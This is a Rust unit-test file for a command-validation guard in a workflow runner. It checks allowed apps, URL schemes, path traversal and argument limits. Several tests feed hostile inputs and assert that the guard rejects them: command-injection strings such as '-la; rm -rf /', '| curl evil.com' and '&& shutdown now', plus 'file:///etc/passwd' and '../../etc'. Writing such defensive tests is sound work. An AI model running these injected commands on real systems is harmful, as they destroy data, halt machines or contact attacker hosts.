use workflow_runner::security::guard::Guard;

fn setup() -> Guard {
    Guard::new()
}

#[test]
fn test_validate_app_allowed() {
    let guard = setup();

    assert!(guard.validate_app("ls").is_ok());
    assert!(guard.validate_app("xdg-open").is_ok());
}

#[test]
fn test_validate_app_blocked() {
    let guard = setup();

    assert!(guard.validate_app("bash").is_err());
    assert!(guard.validate_app("rm").is_err());
}

#[test]
fn test_ls_valid_args() {
    let guard = setup();

    let args = vec!["-la".to_string()];
    let res = guard.validate_args("ls", &args);

    assert!(res.is_ok());
}

#[test]
fn test_ls_invalid_args() {
    let guard = setup();

    let args = vec!["/etc".to_string()];
    let res = guard.validate_args("ls", &args);

    assert!(res.is_err());
}

#[test]
fn test_url_valid() {
    let guard = setup();

    let args = vec!["https://example.com".to_string()];
    let res = guard.validate_args("xdg-open", &args);

    assert!(res.is_ok());
}

#[test]
fn test_url_invalid_scheme() {
    let guard = setup();

    let args = vec!["file:///etc/passwd".to_string()];
    let res = guard.validate_args("xdg-open", &args);

    assert!(res.is_err());
}

#[test]
fn test_url_multiple_args_blocked() {
    let guard = setup();

    let args = vec!["https://a.com".to_string(), "https://b.com".to_string()];
    let res = guard.validate_args("xdg-open", &args);

    assert!(res.is_err());
}

#[test]
fn test_code_valid_path() {
    let guard = setup();

    let args = vec!["./project".to_string()];
    let res = guard.validate_args("code", &args);

    assert!(res.is_ok());
}

#[test]
fn test_code_path_traversal_blocked() {
    let guard = setup();

    let args = vec!["../../etc".to_string()];
    let res = guard.validate_args("code", &args);

    assert!(res.is_err());
}

#[test]
fn test_injection_semicolon_blocked() {
    let guard = setup();

    let args = vec!["-la; rm -rf /".to_string()];
    let res = guard.validate_args("ls", &args);

    assert!(res.is_err());
}

#[test]
fn test_injection_pipe_blocked() {
    let guard = setup();

    let args = vec!["| curl evil.com".to_string()];
    let res = guard.validate_args("ls", &args);

    assert!(res.is_err());
}

#[test]
fn test_injection_and_blocked() {
    let guard = setup();

    let args = vec!["&& shutdown now".to_string()];
    let res = guard.validate_args("ls", &args);

    assert!(res.is_err());
}

#[test]
fn test_argument_length_limit() {
    let guard = setup();

    let long_arg = "a".repeat(300);
    let args = vec![long_arg];

    let res = guard.validate_args("ls", &args);

    assert!(res.is_err());
}

#[test]
fn test_too_many_args() {
    let guard = setup();

    let args = vec![
        "a".to_string(),
        "b".to_string(),
        "c".to_string(),
        "d".to_string(),
        "e".to_string(),
        "f".to_string(),
        "g".to_string(),
        "h".to_string(),
        "i".to_string(),
        "j".to_string(),
        "k".to_string(),
    ];

    let res = guard.validate_args("ls", &args);

    assert!(res.is_err());
}

#[test]
fn test_unknown_app_validation_rule() {
    let guard = setup();

    let args = vec!["test".to_string()];
    let res = guard.validate_args("unknown-app", &args);

    assert!(res.is_err());
}
